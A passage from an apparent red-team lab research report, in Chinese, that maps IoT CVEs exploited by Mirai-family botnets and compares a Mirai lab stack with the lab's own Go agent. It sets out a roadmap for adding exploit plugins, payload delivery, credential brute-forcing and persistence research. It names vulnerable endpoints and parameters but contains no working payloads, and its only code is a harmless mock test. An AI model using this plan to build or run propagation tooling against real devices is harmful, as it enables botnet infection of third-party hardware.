| 23 | **CVE-2019-1653** / **CVE-2019-1652** | Cisco Small Business RV320 / RV325 双 WAN VPN 路由器 | HTTP/HTTPS 80/443 管理面；信息泄露接口 → 认证后 `apply.cgi` 类命令注入 | 1653：未授权下载配置/诊断（凭据→信息泄露）；1652：需认证的命令注入；常串联 | **B+**。1653 CISA KEV 2021-11-03；2019 年 Threatpost 报告活跃扫描/RCE 链；需两步，不是单请求未授权 RCE | [S25][S35] |
| 24 | **CVE-2024-12856** | Four-Faith F3x24 / F3x36 固件 2.0 | HTTP 80，`apply.cgi`（改系统时间）命令注入 | **需认证**；默认口令可把门槛降为低权限；RondoDox 使用 | **A-（在野）但需认证/默认口令**；2024 公开；RondoDox 2025-07 报告 | [S39][S32] |
| 25 | **CVE-2024-7120** | Raisecom MSG1200 / MSG2100E / MSG2200 / MSG2300 固件 3.90 | HTTP 80/443，`list_base_config.php` 的 `template` 参数 | **需认证**；默认/弱口令桥接；Gayfemboy 2025 使用 | **A-（在野）但需认证**；公开 PoC 仓库 `jokeir07x/CVE-2024-7120...`；Fortinet Gayfemboy 报告 | [S39][S33] |
| 26 | **CVE-2021-33044** / **CVE-2021-33045** | Dahua IPC/NVR/XVR/VTH/VTO 等（不支持 NetKeyboard 的旧固件，约 2021-06 前） | DHIP 及 HTTP/HTTPS；`global.login` 的 `clientType=NetKeyboard` 等字段 | **认证绕过**：构造 `global.login` 可获取 session；不是命令注入/RCE；需后续接口/凭据才能控制 | **B**。公开 PoC/大规模在野凭据/认证绕过活动（并非 Mirai 经典 exploit 载荷）；本表用于纠正“Dahua 未授权 RCE”的过度表述 | [S38] |

**核实/易混点（报告中特别标注）**

- **DGN1000 vs CVE-2016-6277**：Fortinet/Wicked 把 :8080 的 DGN1000/DGN2200 v1 归为 setup.cgi 利用（EDB-43055），没有在该文中给 CVE 编号；NVD 的 **CVE-2024-12847** 明确描述 DGN1000 <1.1.00.48 的 setup.cgi 未授权 root RCE；**CVE-2016-6277** 明确覆盖多款 Netgear（R7000/R6400/R8000 等，:8443 Wicked 路径）而非等同于 DGN1000。早期二手文章把两者混写，应以设备/入口分别引用。
- **HG532 的“authenticated”**：NVD 描述为“an authenticated attacker”，而 Check Point、360 Netlab、Unit 42 的在野报告显示 37215 公网被未授权利用；两者不矛盾于“漏洞记录权限向量”与“实际暴露/零日利用”的差别，但报告中必须同时写出。
- **Zyxel 两个编号**：CVE-2017-18368（ViewLog.asp `remote_host`，未授权，CISA KEV）与 CVE-2017-6884（诊断/nslookup `ping_ip`，需认证）是不同入口，不能互相替代。
- **JAWS = MVPower DVR `/shell`**：CVE-2016-20016 的 CNA 描述明确说 JAWS webserver RCE 就是 MVPower CCTV DVR 的 `/shell` web shell；不是两款独立漏洞。
- **AVTECH / DIR-823X / LILIN / Four-Faith / Raisecom**：CVE 权限要求分别为认证/高权限/配置访问/认证/认证；在野利用存在不等于“未授权一键 RCE”，不要把默认口令前提抹掉。
- **TBK CVE-2024-3721**：CNA 分 6.3 PR:L，但 2025-2026 两个 Mirai 变种（RondoDox、Nexcorium）真实武器化，是“CVSS 低估 + 固定 Cookie 绕过”的典型；本仓插件却永远只报 candidate，这与其在野价值不匹配。
- **Hikvision vs Dahua**：Hikvision CVE-2021-36260 是确认的未授权命令注入（KEV、Moobot）；Dahua 更常见的是弱口令/认证绕过 CVE-2021-33044/33045，本次检索未确认与 CVE-2021-36260 同等级的单一未授权 Mirai RCE；不要把两者写成同一类“未授权 RCE”。
- **Eir D1000 / CERT-FR**：CVE-2016-10372 是 Eir D1000 的特定漏洞；CERT-FR 2016-ALE-009 是对更大范围 7547/TCP TR-064 暴露 DSL 路由器的告警，不能把告警中的所有设备型号都当成 Eir D1000。
- **CVE-2025-34036/34043/34037** 是 2025 年的追溯/新分配编号；旧报告经常只用 EDB/厂商博客名。引用时要写“旧 EXP/在野报告 + 2025 CVE”二者，而不是声称 2018 年已有该编号。

---

## 5. 架构支持矩阵：Mirai 实验栈 vs Atomic-Lab Agent

| 架构/ABI | Mirai bot（实验栈构建目标） | Mirai DLR / loader token | Atomic-Lab agent（文档/构建脚本声明） | 对照结论 |
|---|---|---|---|---|
| x86 32-bit (i386/i586) | ✅ `matrix` x86（i586-gcc，静态） | ✅ `x86` | ✅ Linux/386 全量（build-all `-Matrix`） | 重叠；老 x86 路由器/嵌入式可覆盖 |
| x86_64 | ✅ host Zig musl `mirai.x86_64`（token 需改成 x86）；`bin/mirai` 预编译 | ⚠️ 仅 `dlr.x86`，loader 把 `EM_X86_64` 映射 `x86` | ✅ Linux/amd64 全量、`atomiccore` 精简、experimental；Windows x64 全量 | Atomic 原生支持更好；Mirai 把 64 位当 32 位 token 是缺口 |
| ARMv4/ARMv5 32-bit | ✅ `arm`（armv4l-gcc，静态）、`arm5n`（armv5l-gcc，非静态） | ✅ `dlr.arm`（loader token `arm`） | ✅ Linux/armv5（GOARM=5 全量） | 重叠；Mirai 覆盖更老 ARMv4；Atomic 无 ARMv4 目标 |
| ARMv6/ARMv7 32-bit | ✅ `arm7` 以 armv6l-gcc 构建；loader 对 ARMv6/ARMv7 均发 `arm7` | ✅ `dlr.arm7` | ✅ Linux/armv7（GOARM=7 全量）；无单独 armv6 目标 | 重叠但不完全等价：Mirai 的 `arm7` 是 armv6l 构建；Atomic armv7 对 ARMv6 旧核不保证 |
| AArch64 / ARM64 | ❌ 无独立目标；loader 把 `EM_AARCH64` 错映射 `arm` | ❌ 无 `dlr.arm64` | ✅ Linux/arm64 全量（以及 PwnKit harness amd64/arm64） | **Atomic 覆盖 Mirai 缺口**；但 Go agent 体积/依赖不适合低闪存设备 |
| MIPS 大端 32 | ✅ `mips`（mips-gcc，静态） | ✅ `dlr.mips` | ⚠️ `agent-core-linux-mips`（`-tags atomiccore`、GOMIPS=softfloat；仅精简核心，非全功能） | 部分重叠；Atomic 仅核心能力 |
| MIPS 小端 32 | ✅ `mpsl`（mipsel-gcc，静态） | ✅ `dlr.mpsl` | ⚠️ `agent-core-linux-mipsle`（atomiccore，softfloat） | 同上 |
| PowerPC 32 | ✅ `ppc`（powerpc-gcc） | ✅ `dlr.ppc` | ❌ 无 | Mirai 覆盖、Atomic 缺口（现代 IoT 占比低） |
| SPARC | ✅ `spc`（sparc-gcc） | ✅ `dlr.spc` | ❌ 无 | 同上 |
| Motorola 68K | ✅ `m68k`（m68k-gcc） | ✅ `dlr.m68k` | ❌ 无 | 同上；极老设备 |
| SuperH SH4 | ✅ `sh4`（sh4-gcc） | ✅ `dlr.sh4` | ❌ 无 | 同上 |
| ARC | ❌（仅真实 Okiru 变种报告提到 ARC 样本） | ❌ | ❌ 无 | 研究空白；优先级低但可作威胁情报 |
| RISC-V / MIPS64 / ARM Thumb 专用 | ❌ | ❌ | ❌ | 未覆盖 |

**Agent 矩阵与本地产物核实**

- [`docs/ARCHITECTURE.md`](../docs/ARCHITECTURE.md) 与 [`README.md`](../README.md) 声明 8 个平台/架构目标：Windows x64；Linux amd64（full/core/experimental）、386、arm64、armv5、armv7；MIPS/MIPSle（softfloat core）。[`scripts/build-all.ps1`](../scripts/build-all.ps1) 的 `-Matrix` 构建 linux/386、armv5（GOARM=5）、armv7（GOARM=7）、arm64 全量，以及 `-tags atomiccore` 的 linux/amd64、mips、mipsle（GOMIPS=softfloat）。`modernc.org/sqlite` 依赖阻碍 mips 全量，因此 MIPS 只能 core。
- 上游 `tree.json` 的 `bin/` 列出 23 个核心预编译（含 `agent-linux-arm64/armv5/armv7/386`、`agent-core-linux-mips/mipsle` 等）；**本机当前只有 7 个核心二进制**（`agent.exe`、`agent-core-linux-amd64`、`agent-linux-amd64`、`c2.exe`、`c2-tool.exe`、`propagator-worker.exe`、`stress-linux-amd64`），没有 arm 系列/Mirai 预编译。上表“Atomic 支持”指文档与构建脚本声明，不是本机已有产物。
- 体积/适用性：README 记录 `agent-core-linux-amd64` 约 7.8 MB、全量 agent 约 12-13 MB；Mirai host bot 上游预编译约 1.28 MB、DLR host 约 3.2 KB。**Atomic agent 是 Go/TLS/ATM2 的可控后渗透通道，不是为 8-64 MB 闪存、无 glibc、老内核、弱 CPU 的 IoT 设计的“Mirai 替代品”**。架构重叠不等于可在真实 IoT 上落地；真正的 IoT 载荷仍需小型 C/静态 ELF + 按 ABI/内核选型。
- 若要让 Atomic 的投放覆盖更多嵌入式设备：优先保留 `atomiccore` 作为最小 Go 探针；对 MIPS/ARMv5 等不要承诺全功能；考虑新增轻量 C Executor/载荷（非本报告实施项），并修正架构选择逻辑（不能仅按 `GOARCH` 假设 ABI/浮点/内核支持）。

---

## 6. 仓库“已支持 vs 缺口”矩阵与建议优先级

### 6.1 能力矩阵

| 传播能力 | Atomic-Lab 现有实现 | Mirai 实验栈 | 缺口/结论 |
|---|---|---|---|
| Telnet 默认口令登录 | `TelnetConnector` + `credpack` 42 条中的 26 条 Telnet（实际全列表混用）+ `Engine`/`RunJob` | scanner 62 条加权、SYN 23/2323、scanListen 上报、loader 登录 | **已有基础**；需按协议过滤、补 enable/system/sh 交互、补限速/锁定；Mirai 与 Atomic 是两套实现，不要混为一谈 |
| SSH 弱口令 | `SSHConnector`（仅密码）+ 16 条 SSH credpack | 原版不扫 SSH | Atomic 独有；TOFU 仅内存；无锁定反馈 |
| HTTP 管理页登录/默认口令 | 仅 22 条 HTTP credpack 数据；无 HTTP connector | 无 | **缺口 P1**：表单/Basic/Digest/Cookie/CSRF/验证码/锁定 |
| HTTP 未授权命令注入 | 有成熟 HTTP 插件模式和非 IoT Executor；IoT 只有 TBK/DIR-823X check-only | 无（原版只有 Telnet scanner） | **核心缺口 P0** |
| UPnP/SOAP/HNAP/TR-064 | 无插件/无协议基元 | 无 | **缺口 P0/P1**：HG532、Realtek、GPON、D-Link HNAP、Eir TR-064 |
| 指纹→Check→Exploit→投递 框架 | 完整（`ExploitPlugin`、`Registry`、`Enumerate`、Executor、`Deliver`、签名制品） | 原版 hardcode 扫描/loader；无插件注册表 | Atomic 框架可复用；需要新增 IoT Executor 并加入投递白名单 |
| 制品投递 | SSH/Telnet + 多个 Web/容器 Executor；上传→远端 SHA256 校验→nohup；失败清理 | 自己实现 wget/tftp/echo→dlr→bot；HTTP 下载无签名校验 | Atomic 投递更安全；IoT 插件若不返回 Executor 则无法投递（TBK/D-Link 现状） |
| 按目标架构自动选载荷 | 无（Artifact 由 job 指定；`GOARCH` 仅元数据） | loader 识别 ELF 并映射 token，但不支持真 arm64/x86_64 token | **缺口 P1**：资产指纹架构→载荷 token 映射；避免 AArch64→arm 错投 |
| 持久化/反再感染 | 无 IoT 持久化；Agent 有后渗透模块但与 IoT 传播独立 | 原版 watchdog/killer；KILLER_REBIND_SSH 只是占端口 | **研究缺口 P2**：init/rc.local/systemd/cron、iptables 封口、进程伪装（Nexcorium/Mozi 在野手法） |
| P2P/DHT/去中心化分发 | 无 | 无（原版中心 CNC/loader） | **P2 研究**：Mozi/Hajime 类 DHT 签名配置、节点自托管 HTTP；仅隔离研究，不接入运行 C2 |
| 资产发现 | Scope/目标列表/插件端口元数据；无 IoT 专用发现（UPnP/TR-064/SNMP/SSDP） | 原版随机 SYN 扫 23/2323 | P1：先做只读 SSDP/UPnP/TR-064/HNAP 发现与端口指纹，避免盲扫 |
| 凭据/范围安全 | Scope fail closed、protected IP、密码脱敏、制品签名、SHA256 | `MIRAI_SCAN_CIDRS` fail closed；其余多处默认回环，但配置错误风险自担 | Atomic 侧更完整；注意 worker 默认无限尝试；Mirai 侧 loader 无目标 CIDR 白名单 |

### 6.2 路线图（P0 / P1 / P2）

> 优先级权衡：**高价值（在野长尾/近期活动）× 现有插件框架可复用 × 可在本机 mock 中确定性验证**。P0 不要求真实设备；全部先用 `httptest`/本地 mock Telnet 验收到请求级。

#### P0（先做，预计直接提升 IoT 传播面）

| 优先级 | 工作项 | 理由/在野证据 | 复用与验收标准 |
|---:|---|---|---|
| P0-1 | **通用 IoT HTTP/SOAP 基元 + mock 测试套件**：`HTTPRequest`/`HTTPSOAP`/`HNAP` 模板、受控超时/限长、同源重定向限制、`HTTPCommandExecutor`（注入命令→解析 marker 输出；Upload 可按现有 HTTP Executor 模式实现并加入 `deliverySupportedKind`） | 表 4 中 20+ 设备都是 HTTP/SOAP 命令注入；现有 17 个插件已证明 HTTP Executor 模式可行 | 扩展现有 `targetScopedClient`/`shellQuote` 风格；新增 Go `httptest` 正反例、无凭据/无 payload 的 Check 断言、Exploit 仅 Check 通过才发；Artifact 投递只有 Executor→Deliver 一条路径 |
| P0-2 | **Huawei HG532 CVE-2017-17215**：指纹 HG532/37215；SOAP `DeviceUpgrade_1` 的 `NewStatusURL`/`NewDownloadURL`；Check 用无命令探针，Exploit 受控执行命令并解析输出 | Satori/Okiru 2017、Nexcorium 2026 内嵌；P0 最高复用价值，SOAP 基元同时服务 Realtek | Mock SOAP 服务：解析 XML 字段、在响应中回显 marker（不执行 shell）；验证未授权场景、超时、畸形 SOAP、非目标 404、重定向离开目标；在真实 VM 前不出本机 |
| P0-3 | **Realtek SDK miniigd CVE-2014-8361**：52869 `/upnp/control/...` SOAP `NewInternalClient`；Check 用空/良性字段，Exploit 注入命令 | KEV 2023-09-18；Satori/Mozi/Gafgyt 长期使用；盲命令注入，可用回连/HTTP 下载作为确认 | 复用 P0-1 SOAP 基元；Mock 用 `NewInternalClient` 中 marker 回显；验证盲执行场景下的回调确认与超时；不要求真实 UPnP 设备 |
| P0-4 | **GPON CVE-2018-10561/10562**：8080 `/GponForm/diag_Form?images/` + `dest_host`；两阶段 Check（auth bypass 证据→命令注入）与 Exploit | Satori/Omni/Mozi 已武器化；两个 CVE、一个简单 HTTP 链，容易 mock | httptest 分别模拟“需 auth bypass 才回显”“仅 bypass 无注入”“补丁后”三种；断言请求顺序与不重复登录；在野载荷可从 URL 路径验证 |
| P0-5 | **D-Link DSL-2750B CVE-2016-20017**：`login.cgi` 的 `cli` 参数；Check 用无害 marker，Exploit 命令执行→投递 | CISA KEV 2024-01-08；在野 2016-2022；未授权 HTTP，低复杂度 | 新增插件 ID（建议 `V-29-dlink-dsl2750b-2016-20017`）；mock `login.cgi` 检查 `cli`；验证不含 `cli` 的 fingerprint 请求；Artifact 投递到 mock shell Executor |
| P0-6 | **MVPower DVR / JAWS CVE-2016-20016**：`/shell` URI；未授权 root 执行；检查只做指纹/端点存活 | 9.8 CVSS、EDB-41471、Reaper/Mozi/Wicked、在野 2017-2022；实现最简单 | `/shell` 可设计为 HTTP 命令 Executor（每次命令 POST/GET）；Mock 仅回显 marker；验证 `/shell` 非 200/404 不候选；P0 中最适合先发 |
| P0-7 | **TBK CVE-2024-3721 升级**：在现有指纹、Check 基础上新增受控 Exploit（带回连/在 mock 上确认 echo）与 HTTP Executor 投递 | 已有插件但永远 `check_only`；RondoDox/Nexcorium 在野；P0 现成入口 | 保留只读 candidate Check 作为默认安全模式；新增显式 `EnableExploit` 路径；mock `/device.rsp` 解析 `mdb/mdc`、验证无注入时零副作用；修复 `Vulnerable` 判定必须基于实际命令回显而非候选 |

> P0-1 是基元，P0-2/3/4/5/6/7 应按“基元完成→逐个插件→逐个 mock 测试”顺序交付；每个插件都必须具备：ID/元数据、只读 Fingerprint/Check、默认不执行的 Exploit 门控、mock 正反例、超时/重定向/长度边界、Scope 拒绝测试。

#### P1（第二阶段，需要认证会话或扩展发现/投递能力）

| 优先级 | 工作项 | 理由 | 依赖/验收 |
|---:|---|---|---|
| P1-1 | **HTTP 认证会话（表单/Basic/Digest/Cookie/CSRF token）与默认口令桥接** | 解锁 CVE-2025-29635、CVE-2016-15047、CVE-2025-34129、CVE-2024-12856、CVE-2024-7120、CVE-2023-33538；这些是“认证后命令注入”高频项 | Mock 登录页/CSRF/会话过期/锁定；先 Check 指纹再登录，禁止在 Check 阶段发默认口令；记录登录成功→Exploit 的审计；与 credpack HTTP 22 条打通 |
| P1-2 | **D-Link DIR-823X CVE-2025-29635 从 check-only 升级为受控利用** | KEV 2026-04-24、Mirai 2026 活动；现有插件已完成指纹/端点 Check；只差认证 + POST 注入 | 用 P1-1 登录 mock；验证 PR:H 语义（无管理员会话必失败）；不把“公开 PoC”误写成未授权；需 Artifact 投递时新增 HTTP Executor kind |
| P1-3 | **TP-Link Archer AX21 CVE-2023-1389**：`/cgi-bin/luci;stok=/locale` `country`；未授权 root 注入 | 2023-2026 多个家族持续使用；入口简单，但目标较新，公共设备量/取得难度需资产评估 | 复用 P0 HTTP 基元；mock `country` 回显 marker；检查路径编码/分号 URL 处理；与 TP-Link WR940N（认证型）分开 |
| P1-4 | **Netgear DGN1000 CVE-2024-12847、Zyxel P660HN-T1A CVE-2017-18368、Linksys E 系 CVE-2025-34037** | 三个都是未授权 HTTP 命令注入、公开 EXP/在野长尾；可共用 HTTP 基元；DGN/Zyxel 有 KEV/长期在野 | 每个各建 mock 路由（setup.cgi/ViewLog.asp/tmUnblock.cgi）；测试认证绕过路径、错误参数不触发；Linksys 要区分 E1500/E2500 旧 EDB-24475 与 CVE-2025-34037 型号清单 |
| P1-5 | **GeoVision CVE-2018-25118、Vacron CVE-2025-34043、AVTECH CVE-2016-15047、LILIN CVE-2025-34129** | 均为 2025-2026 仍在野的 IoT 摄像头/DVR 线；GeoVision/Vacron 未授权，AVTECH/LILIN 需认证（依赖 P1-1）；补全 DVR/NVR 面 | 按厂商分配 P1 批次；`/PictureCatch.cgi`、`board.cgi`、CloudSetup.cgi、LILIN XML 上传分别 mock；LILIN 需模拟配置同步触发命令的延迟，不可在本机真执行 XML 命令 |
| P1-6 | **凭据加载按协议过滤 + 安全默认策略**：worker 按 target/service 只喂对应协议凭据；默认启用有上限的尝试数/退避/冷却（或至少 job 模板强制）；增加 jitter；SSH/Telnet 分别排序/按 vendor 指纹筛选 | 当前 42 条混合导致无效尝试/锁定；默认无上限/无延迟不利于真实设备复现 | 单测断言 SSH 目标只收到 16 条 SSH 条目、Telnet 只收到 26 条；`RunJob` 默认策略或 job schema 验；日志/指标报 `locked_out`；不得回显口令 |
| P1-7 | **只读 IoT 发现 + 架构/payload 选择**：SSDP/UPnP/TR-064/HNAP/HTTP 指纹探测；资产属性标注 vendor/model/firmware hint/arch；Artifact 选择按架构/ABI（不只 GOARCH）并修正 Mirai loader 的 AArch64→arm 误映射 | Mirai 只扫 23/2323；多数新漏洞在 80/443/8080/37215/52869/7547；Atomic 交付需要正确二进制 | 所有发现仅只读请求；mock SSDP/SOAP 描述服务；扫描范围受 Scope；不把“发现端口”当作漏洞确认 |
| P1-8 | **Cisco RV320/RV325（CVE-2019-1653→1652）等两阶段链** | 信息泄露→凭据/命令注入的代表链；补全路由器管理面类别 | 先做 1653 只读配置泄露 Check，再做 1652 认证后注入；mock 两阶段；不把两步简化为未授权 RCE |

#### P2（研究/长线；不阻塞 P0/P1）

| 优先级 | 工作项 | 说明 |
|---:|---|---|
| P2-1 | **认证后/配置型 IoT 插件**：Four-Faith CVE-2024-12856、Raisecom CVE-2024-7120、TP-Link CVE-2023-33538、LILIN CVE-2025-34129、AVTECH（若 P1 未完成） | 依赖 P1-1 HTTP 会话；TP-Link WR 系列 KEV 但野外样本参数错误，需先验证 PoC 成功率；不要为“数量”硬凑 |
| P2-2 | **内存破坏/复杂载荷型**：Tenda AC15 CVE-2018-5767、Hikvision CVE-2021-36260（复杂命令注入/特定机型载荷）、Dahua CVE-2021-33044/33045（认证绕过，不是 RCE） | 需要固件级 ASLR/NX/ABI 适配或特定请求构造，mock 只能验证协议层，不能证明真实设备可利用；优先级低于命令注入 |
| P2-3 | **持久化/自愈/反再感染研究**：Nexcorium 的 `/usr/local/bin/sysd`+inittab+rc.local+systemd+cron+自校验复制+自删；Mozi 的进程伪装、iptables 封 SSH/Telnet、节点本地 HTTP 分发 | 只在隔离实验机制研究；这些行为与实验室“可观测、可清理、可复现”目标冲突，不建议接入运行中 C2 |
| P2-4 | **P2P/DHT 与去中心化下发威胁建模**：Mozi/Hajime 的 DHT/签名配置、节点发现、自托管 HTTP；评估检测信号（DHT 端口、异常配置签名） | 仅防御研究/离线仿真；不把 P2P 接入 Atomic-Lab 生产 C2 |
| P2-5 | **Mirai 实验栈自身演进（可选）**：本机安装 Zig 后补 C 组件构建；把 ARMv4/ARMv5/MIPS/PPC/SH4/m68k 矩阵跑起来；修 loader 的 64-bit 映射；增加 arm64 DLR/bot 目标（需真实交叉编译/测试）；将 Satori 式“内置 exploit”作为**独立实验固件**而非并入 Atomic 主栈 | 当前仅 host x86_64 可构建；跨架构需要旧工具链；Mirai 栈是参考/检测夹具，不建议直接接入生产 C2 或办公主机 |
| P2-6 | **ARC/RISC-V/更多嵌入式 ABI、轻量 C Executor** | 真实 Okiru 已提及 ARC；Atomic Go agent 体积/依赖不适合低闪存设备；可在独立研究分支评估轻量 C 载荷，不修改运行中 C2/VM |

### 6.3 隔离靶场如何用 mock HTTP/Telnet 验证插件（不碰真实设备）

**总原则**：所有 mock 只监听 `127.0.0.1:0`（由内核分配临时端口）；测试进程不配置真实设备地址、不设置外网出口；`Scope` 仅允许 `127.0.0.1/32`；不把 `MIRAI_SCAN_CIDRS` 扩大；不运行 `bin/mirai` 的 host bot（含 `KILLER_REBIND_SSH`）；不把 `scanListen` 接到真实网络。测试只证明协议行为/状态机/边界，不证明真实固件可利用。

**A. HTTP/SOAP 插件 mock（直接照现有测试模式）**

- 用 Go `net/http/httptest.NewServer` 创建路由：`/`、`/device.rsp`、`/goform/set_prohibiting`、`/ctrlt/DeviceUpgrade_1`、`/upnp/control/...`、`/GponForm/diag_Form` 等；`mockTarget(t, srv)` 把 `srv.URL` 转成 `Target{Address:"127.0.0.1", Port, Protocol:"http"}`（现有 [`tbk_dvr_test.go`](../internal/propagation/exploit/tbk_dvr_test.go)、[`dlink_dir823x_test.go`](../internal/propagation/exploit/dlink_dir823x_test.go) 已示范）。
- **正例**：模拟设备指纹（标题/固件串）；对“漏洞”请求，mock **解析请求参数中的 marker 并把它放入响应**（或返回模拟 HTTP 200/命令回显），**绝不真的执行 shell/系统命令**；确认插件的 `Check`/`Exploit` 能识别回显。
- **反例矩阵**：非目标型号；端点 404/410；401/403 认证门；错误固件版本；参数缺失；URL 编码/重复参数；响应超过 64 KiB/8 KiB 限制；慢响应（超过插件 Timeout）；连接拒绝；同源重定向（≤3 允许）；**跨主机/跨端口重定向必须不跟随**；畸形 SOAP/非 XML/截断响应。
- **无副作用断言**：像 TBK/D-Link 测试一样记录 `Method/Path/RawQuery/Header/Body`，断言 Check 阶段只有 GET、无凭据、无注入字符、无 body；Exploit 只有显式启用且 Check 为真才发，并且对 mock 的请求数在允许范围；错误场景不产生写操作。
- **SOAP/HNAP mock**：`httptest` handler 检查 `Content-Type: text/xml`/`SOAPAction`/XML 字段（`NewStatusURL`/`NewDownloadURL`/`NewInternalClient`/`GetDeviceSettings`/`NewNTPServer`）；用 XML 模板返回厂商风格 SOAP 响应；对盲注入漏洞（Realtek）在响应中回显 marker 或通过本地 mock 回调确认；不要用真实 vendor 固件的 shell 语法做测试。
- **认证后插件**：mock 登录页 + session cookie + CSRF token；验证未登录/过期/错误口令/锁定阈值时的行为；只有显式 `Exploit` 模式才允许使用默认口令；Check 永远不能尝试口令（与现有 TBK/DIR-823X 安全契约一致）。

**B. Telnet mock（沿用现有 [`telnet_test.go`](../internal/propagation/telnet_test.go)）**

- 用 `net.Listen("tcp","127.0.0.1:0")` 起伪 Telnet 服务；发送 `IAC WILL ECHO`、`IAC WILL SGA` 触发协商；按脚本输出 `login:`/`password:`/shell 提示；记录客户端是否回送 WILL/DO、是否正确发送用户名/口令；模拟错误口令 `Login incorrect`、无提示、慢响应、EOF、超长 banner。
- 扩展模拟：`enable`/`system`/`sh` 提示、`cat /proc/...`/`uname` 架构回显、BusyBox `wget`/`tftp` applet 缺失/可用（测试 loader 分支）、shell marker 回显、锁定 banner（`Too many attempts`/`temporarily blocked`）以测试 `CredentialPolicy`；mock 只回显文本，不执行客户端发来的命令。
- 现有 `TestTelnetConnectorLoginRunUpload` 已覆盖 IAC、登录、运行 marker、base64 上传和错误口令；可在同一文件添加 mock 篡改/超时/锁定场景，不连接外部地址。

**C. SSH mock（沿用现有 [`ssh_test.go`](../internal/propagation/ssh_test.go)）**

- 用 `golang.org/x/crypto/ssh.NewServerConn` + `PasswordCallback` 在 `127.0.0.1:0` 起服务；`session` 处理 `exec`/`stdin` 捕获上传字节并返回自造 `sha256sum` 输出；测试 `Run`、退出码、输出 1 MiB 截断、Upload 路径/大小限制、TOFU 主机密钥变更、非认证失败分类。
- 若要端到端验证 `propagation.Deliver`：mock SSH 收到的文件后计算真实 SHA256 返回；故意返回错误 digest 验证清理/失败；仅用测试样本 artifact（几 KB 文本），不投放真实攻击载荷。

**D. 投递/状态机验收**

- 单元级：用 fake Executor 或现有 mock SSH/Telnet 验证 `Deliver` 的上传→SHA256→nohup→失败清理；
- 插件级：`V-25/V-26` 用现有 httptest；新增插件必须覆盖 `Fingerprint`、`Check`、`Exploit` 三阶段超时以及 `Enumerate` 的 `not_vulnerable`/`error` 路径；
- worker 级：可对 `RunJob`/`CredentialPolicy` 用 mock Connector/Engine 测并发、重试、cooldown，而不是对真实设备；禁止把 mock 凭据/默认口令用于 any 非 127.0.0.1 目标。

**可选的最小 httptest 正例骨架（仅示意，不执行真实命令）**

```go
func TestMockDeviceCandidate(t *testing.T) {
    var hits []string
    srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
        hits = append(hits, r.Method+" "+r.URL.RequestURI())
        switch r.URL.Path {
        case "/":
            io.WriteString(w, `<html><title>AHD Login</title>TBK DVR device.rsp</html>`)
        case "/device.rsp":
            // 模拟“设备已解析参数”；测试里只回显，不执行 shell。
            fmt.Fprint(w, `{"marker":"ATOMIC_TEST_MARKER"}`)
        default:
            http.NotFound(w, r)
        }
    }))
    defer srv.Close()
    // mockTarget 将 httptest server URL 转为 127.0.0.1:port 的 Target；
    // 断言未启用 Exploit 时没有写请求/注入参数；正例仅在 mock 中验证解析逻辑。
}
```

> 注意：该骨架只是 mock 测试模式示意，**不是 exploit 代码**；真实固件利用的请求构造/内存布局不应在宿主机测试里执行。

---

## 7. 公开来源

### 7.1 本地仓库证据（相对本报告）

- [`mirai/README.md`](../mirai/README.md)（组件/默认端点/构建/验证状态）
- [`docs/MIRAI-LAB-EDITION.md`](../docs/MIRAI-LAB-EDITION.md)（实验版改造与边界）
- [`mirai/mirai/bot/scanner.c`](../mirai/mirai/bot/scanner.c)、[`scanner.h`](../mirai/mirai/bot/scanner.h)、[`config.h`](../mirai/mirai/bot/config.h)、[`attack.h`](../mirai/mirai/bot/attack.h)、[`killer.c`](../mirai/mirai/bot/killer.c)
- [`mirai/loader/src/connection.c`](../mirai/loader/src/connection.c)、[`server.c`](../mirai/loader/src/server.c)、[`headers/includes.h`](../mirai/loader/src/headers/includes.h)、[`dlr/main.c`](../mirai/dlr/main.c)
- [`mirai/build.sh`](../mirai/build.sh)、[`mirai/mirai/build.sh`](../mirai/mirai/build.sh)、[`mirai/loader/build.sh`](../mirai/loader/build.sh)、[`mirai/dlr/build.sh`](../mirai/dlr/build.sh)
- [`scripts/build-mirai.ps1`](../scripts/build-mirai.ps1)、[`scripts/build-all.ps1`](../scripts/build-all.ps1)
- [`internal/propagation/exploit/registry.go`](../internal/propagation/exploit/registry.go)、[`types.go`](../internal/propagation/exploit/types.go)、[`enumerator.go`](../internal/propagation/exploit/enumerator.go)、全部插件源文件与测试
- [`internal/propagation/engine.go`](../internal/propagation/engine.go)、[`credentials.go`](../internal/propagation/credentials.go)、[`telnet.go`](../internal/propagation/telnet.go)、[`ssh.go`](../internal/propagation/ssh.go)、[`job.go`](../internal/propagation/job.go)、[`artifact.go`](../internal/propagation/artifact.go)、[`scope.go`](../internal/propagation/scope.go)
- [`cmd/propagator-worker/main.go`](../cmd/propagator-worker/main.go)、[`cmd/propagator-worker/auto.go`](../cmd/propagator-worker/auto.go)
- [`internal/credpack/credpack.go`](../internal/credpack/credpack.go)、[`internal/credpack/default_pack.json`](../internal/credpack/default_pack.json)
- [`internal/botnet/catalog.go`](../internal/botnet/catalog.go)、[`catalog.json`](../internal/botnet/catalog.json)、[`families.go`](../internal/botnet/families.go)、[`docs/BOTNET-ECOSYSTEM.md`](../docs/BOTNET-ECOSYSTEM.md)
- [`docs/BOTNET-VULNERABILITY-MATRIX.md`](../docs/BOTNET-VULNERABILITY-MATRIX.md)（既有 IoT 矩阵，供交叉核对；本报告独立重算凭据/目录并补充 Mirai 源码与变种分析）
- [`_meta/tree.json`](../_meta/tree.json)、`_meta/mirai-download-result.csv`、`_meta/mirai-tree-list.tsv`、`_meta/botnet-catalog-compact.tsv`

### 7.2 外部公开来源

| 编号 | 来源 |
|---|---|
| S1 | CISA, “Heightened DDoS Threat Posed by Mirai and Other Botnets” (TA16-288A), 2016-10-14. https://www.cisa.gov/news-events/alerts/2016/10/14/heightened-ddos-threat-posed-mirai-and-other-botnets |
| S2 | Check Point Research, “Huawei Home Routers in Botnet Recruitment”, 2017-12-21. https://research.checkpoint.com/2017/good-zero-day-skiddie/ |
| S3 | 360 Netlab, “Warning: Satori, a Mirai Branch Is Spreading in Worm Style on Port 37215 and 52869”, 2017-12-06. https://blog.netlab.360.com/warning-satori-a-new-mirai-variant-is-spreading-in-worm-style-on-port-37215-and-52869-en/ |
| S4 | 360 Netlab, “Mozi, Another Botnet Using DHT”, 2019-12-23. https://blog.netlab.360.com/mozi-another-botnet-using-dht/ |
| S5 | Palo Alto Networks Unit 42, “IoT Malware Evolves to Harvest Bots by Exploiting a Zero-day Home Router Vulnerability”, 2018-01-11. https://unit42.paloaltonetworks.com/unit42-iot-malware-evolves-harvest-bots-exploiting-zero-day-home-router-vulnerability/ |
